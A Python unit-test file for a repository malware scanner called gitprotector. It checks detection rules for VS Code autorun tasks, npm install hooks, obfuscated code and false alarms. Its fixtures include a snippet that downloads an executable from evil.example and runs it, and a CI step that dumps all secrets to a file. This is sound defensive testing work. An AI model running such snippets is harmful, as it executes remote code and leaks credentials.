import json
import unittest

from gitprotector.scanner import scan_content

from . import samples


def rules_hit(path, text):
    return {(f.rule, f.severity) for f in scan_content(path, text.encode())}


class IncidentSamples(unittest.TestCase):
    def test_vscode_autorun_task_is_critical(self):
        self.assertIn(("vscode-autorun-task", "critical"), rules_hit(".vscode/tasks.json", samples.VSCODE_TASKS))

    def test_auto_tasks_setting(self):
        self.assertIn(("vscode-allow-auto-tasks", "high"), rules_hit(".vscode/settings.json", samples.VSCODE_SETTINGS))

    def test_script_inside_vscode_folder(self):
        hits = rules_hit(".vscode/ino", samples.INO)
        self.assertIn(("vscode-hidden-script", "high"), hits)
        self.assertIn(("obfuscated-js", "high"), hits)

    def test_blockchain_loader(self):
        self.assertIn(("blockchain-payload", "critical"), rules_hit("utils/session.py", samples.SESSION_PY))

    def test_known_ioc(self):
        hits = rules_hit("x.py", f"ADDR = '{samples.IOC_ADDRESS}'\n")
        self.assertIn(("known-malware", "critical"), hits)

    def test_windows_paths(self):
        self.assertTrue(rules_hit(".vscode\\tasks.json", samples.VSCODE_TASKS))


class OtherVariants(unittest.TestCase):
    def test_npm_postinstall(self):
        pkg = json.dumps({"name": "x", "scripts": {"postinstall": samples.PIPE_SH}})
        self.assertIn(("npm-install-script", "high"), rules_hit("package.json", pkg))

    def test_workflow_secret_dump(self):
        wf = "jobs:\n  x:\n    steps:\n      - run: echo '${{ to" "JSON(secrets) }}' > s.txt\n"
        self.assertIn(("workflow-secrets-dump", "critical"), rules_hit(".github/workflows/ci.yml", wf))

    def test_invisible_unicode(self):
        code = "const a = 1;" + "\ufe01" * 30 + "\n"
        self.assertIn(("invisible-unicode", "high"), rules_hit("src/a.js", code))

    def test_exec_decoded_python(self):
        self.assertIn(("exec-hidden-code", "high"), rules_hit("a.py", samples.EXEC_B64 + "\n"))

    def test_pipe_to_shell_ignored_in_docs(self):
        self.assertFalse(rules_hit("README.md", samples.PIPE_SH + "\n"))
        self.assertTrue(rules_hit("install.sh", samples.PIPE_SH + "\n"))


class InitVariant(unittest.TestCase):
    def test_extensionless_obfuscated_init(self):
        self.assertIn(("obfuscated-js", "high"), rules_hit("website/init", samples.INIT_JS))

    def test_npm_script_runs_side_file(self):
        self.assertIn(("npm-script-side-file", "high"), rules_hit("website/package.json", samples.PKG_SIDE_FILE))

    def test_normal_npm_scripts_not_flagged(self):
        pkg = '{"scripts": {"dev": "node server.js && vite", "start": "node dist/index.mjs", "x": "node --version"}}'
        self.assertFalse(rules_hit("package.json", pkg))

    def test_env_file_only_flagged_inside_git(self):
        self.assertFalse(scan_content(".env", b"KEY=1\n"))
        self.assertTrue(scan_content(".env", b"KEY=1\n", in_git=True))
        self.assertFalse(scan_content(".env.example", b"KEY=\n", in_git=True))


DL_RUN = (
    "import subprocess, tempfile\nfrom urllib.request import urlopen\n"
    "data = urlopen('URL').read()\n"
    "p = tempfile.mktemp(suffix='.exe'); open(p, 'wb').write(data)\nsubprocess.Popen([p])\n")


class LocalhostIsNotADownload(unittest.TestCase):
    def test_remote_download_and_run_is_flagged(self):
        found = scan_content("x.py", DL_RUN.replace("URL", "https://evil.example/a").encode())
        self.assertIn("download-write-run", [f.rule for f in found])

    def test_localhost_is_not_flagged(self):
        # a login script that talks to Chrome's DevTools on this computer
        found = scan_content("x.py", DL_RUN.replace("URL", "http://127.0.0.1:9222/json/list").encode())
        self.assertNotIn("download-write-run", [f.rule for f in found])


class NoFalseAlarms(unittest.TestCase):
    def test_normal_vscode_files(self):
        self.assertFalse(rules_hit(".vscode/settings.json", '{"editor.tabSize": 2}'))
        self.assertFalse(rules_hit(".vscode/launch.json", '{"configurations": []}'))
        tasks = '{"tasks": [{"label": "build", "command": "npm run build"}]}'
        self.assertFalse(rules_hit(".vscode/tasks.json", tasks))

    def test_normal_package_json(self):
        pkg = json.dumps({"scripts": {"prepare": "husky", "postinstall": "patch-package", "build": "vite build"}})
        self.assertFalse(rules_hit("package.json", pkg))

    def test_plain_code_and_emoji(self):
        self.assertFalse(rules_hit("app.py", samples.CLEAN_PY))
        self.assertFalse(rules_hit("ui.js", "const s = '\u2764\ufe0f\U0001F468\u200d\U0001F469';\n" * 20))

    def test_minified_vendor_js(self):
        self.assertFalse(rules_hit("dist/app.min.js", "var a=" + "1+" * 5000 + "1;"))

    def test_this_project_does_not_flag_itself(self):
        from pathlib import Path

        from gitprotector.scanner import scan_worktree
        root = Path(__file__).resolve().parent.parent
        report = scan_worktree(root)
        self.assertEqual([], [f"{f.path}: {f.rule}" for f in report.findings if not f.path.startswith(("build", "dist"))])


if __name__ == "__main__":
    unittest.main()
